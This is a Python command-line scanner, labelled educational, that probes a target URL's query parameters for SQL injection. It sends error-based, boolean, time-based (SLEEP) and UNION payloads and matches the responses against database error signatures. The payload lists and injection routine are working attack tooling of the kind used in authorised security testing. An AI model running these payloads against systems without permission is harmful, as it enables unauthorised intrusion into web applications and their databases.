#!/usr/bin/env python3
"""
Educational SQL Injection Scanner
USE ONLY ON AUTHORIZED TARGETS.
"""

import argparse
import json
import logging
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import parse_qs, urlparse

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Missing dependencies.")
    print("Run: pip install -r requirements.txt")
    sys.exit(1)

SQL_ERROR_SIGNATURES = [
    r"SQL syntax.*?MySQL",
    r"Warning.*?\Wmysqli?_",
    r"You have an error in your SQL syntax",
    r"PostgreSQL.*?ERROR",
    r"Microsoft SQL",
    r"ORA-\d{5}",
    r"SQLite\.Exception",
]

SQL_ERROR_REGEX = re.compile("|".join(SQL_ERROR_SIGNATURES), re.IGNORECASE)

ERROR_PAYLOADS = ["'", '"', "')", '")']
BOOLEAN_PAYLOADS = [
    ("' AND '1'='1", "' AND '1'='2"),
]
TIME_PAYLOADS = [
    "' AND SLEEP({delay})-- -",
]
UNION_PAYLOADS = [
    "' UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL-- -",
]

class RateLimiter:
    def __init__(self, rate):
        self.delay = 1.0 / rate
        self.lock = threading.Lock()
        self.last = 0

    def wait(self):
        with self.lock:
            now = time.time()
            elapsed = now - self.last
            if elapsed < self.delay:
                time.sleep(self.delay - elapsed)
            self.last = time.time()

class SQLiScanner:
    def __init__(self, args):
        self.url = args.url
        self.cookies = self.parse_cookie(args.cookie)
        self.rate_limiter = RateLimiter(args.rate)
        self.timeout = args.timeout
        self.delay = args.time_delay
        self.threshold = args.time_threshold
        self.findings = []

        logging.basicConfig(
            filename=args.log,
            level=logging.INFO,
            format="%(asctime)s [%(levelname)s] %(message)s"
        )

    def parse_cookie(self, cookie_str):
        if not cookie_str:
            return {}
        cookies = {}
        for item in cookie_str.split(";"):
            if "=" in item:
                k, v = item.strip().split("=", 1)
                cookies[k] = v
        return cookies

    def request(self, params):
        self.rate_limiter.wait()
        start = time.time()

        response = requests.get(
            self.url,
            params=params,
            cookies=self.cookies,
            timeout=self.timeout
        )

        elapsed = time.time() - start
        return response, elapsed

    def discover_params(self):
        parsed = urlparse(self.url)
        qs = parse_qs(parsed.query)

        return {k: v[0] for k, v in qs.items()}

    def log_finding(self, vuln_type, param, payload, evidence):
        finding = {
            "url": self.url,
            "param": param,
            "type": vuln_type,
            "payload": payload,
            "evidence": evidence,
        }

        self.findings.append(finding)

        logging.warning(
            f"[{vuln_type}] param={param} payload={payload}"
        )

        print(f"[VULN] {param} -> {vuln_type}")

    def scan_param(self, param, value):
        base_params = self.discover_params()

        baseline_response, _ = self.request(base_params)
        baseline_len = len(baseline_response.text)

        for payload in ERROR_PAYLOADS:
            test_params = base_params.copy()
            test_params[param] = value + payload

            response, _ = self.request(test_params)

            if SQL_ERROR_REGEX.search(response.text):
                self.log_finding(
                    "error-based",
                    param,
                    payload,
                    "SQL error message detected"
                )

        for true_payload, false_payload in BOOLEAN_PAYLOADS:
            true_params = base_params.copy()
            false_params = base_params.copy()

            true_params[param] = value + true_payload
            false_params[param] = value + false_payload

            true_resp, _ = self.request(true_params)
            false_resp, _ = self.request(false_params)

            true_len = len(true_resp.text)
            false_len = len(false_resp.text)

            if abs(true_len - baseline_len) < 20 and abs(false_len - baseline_len) > 50:
                self.log_finding(
                    "boolean-based",
                    param,
                    false_payload,
                    "True/False response difference detected"
                )

        for payload in TIME_PAYLOADS:
            injected = payload.format(delay=self.delay)

            test_params = base_params.copy()
            test_params[param] = value + injected

            _, elapsed = self.request(test_params)

            if elapsed >= self.threshold:
                self.log_finding(
                    "time-based",
                    param,
                    injected,
                    f"Response delayed by {elapsed:.2f}s"
                )

        for payload in UNION_PAYLOADS:
            test_params = base_params.copy()
            test_params[param] = value + payload

            response, _ = self.request(test_params)

            if "version" in response.text.lower() or "mysql" in response.text.lower():
                self.log_finding(
                    "union-based",
                    param,
                    payload,
                    "Potential UNION query behavior detected"
                )

    def run(self):
        params = self.discover_params()

        if not params:
            print("[!] No parameters found.")
            return

        print(f"[INFO] Found parameters: {list(params.keys())}")

        with ThreadPoolExecutor(max_workers=4) as executor:
            futures = [
                executor.submit(self.scan_param, k, v)
                for k, v in params.items()
            ]

            for future in as_completed(futures):
                future.result()

        with open("sqli_scan.json", "w") as f:
            json.dump(self.findings, f, indent=2)

        print("[INFO] Scan complete.")
        print("[INFO] Results saved to sqli_scan.json")

def main():
    parser = argparse.ArgumentParser(description="Educational SQLi Scanner")

    parser.add_argument("-u", "--url", required=True, help="Target URL")
    parser.add_argument("--cookie", help="Cookie string")
    parser.add_argument("--rate", type=int, default=5, help="Requests/sec")
    parser.add_argument("--timeout", type=int, default=10)
    parser.add_argument("--time-delay", type=int, default=5)
    parser.add_argument("--time-threshold", type=float, default=4.0)
    parser.add_argument("--log", default="sqli_scan.log")

    args = parser.parse_args()

    print("=" * 60)
    print(" EDUCATIONAL SQL INJECTION SCANNER ")
    print("=" * 60)
    print("Authorized targets only.")
    print()

    scanner = SQLiScanner(args)
    scanner.run()

if __name__ == "__main__":
    main()
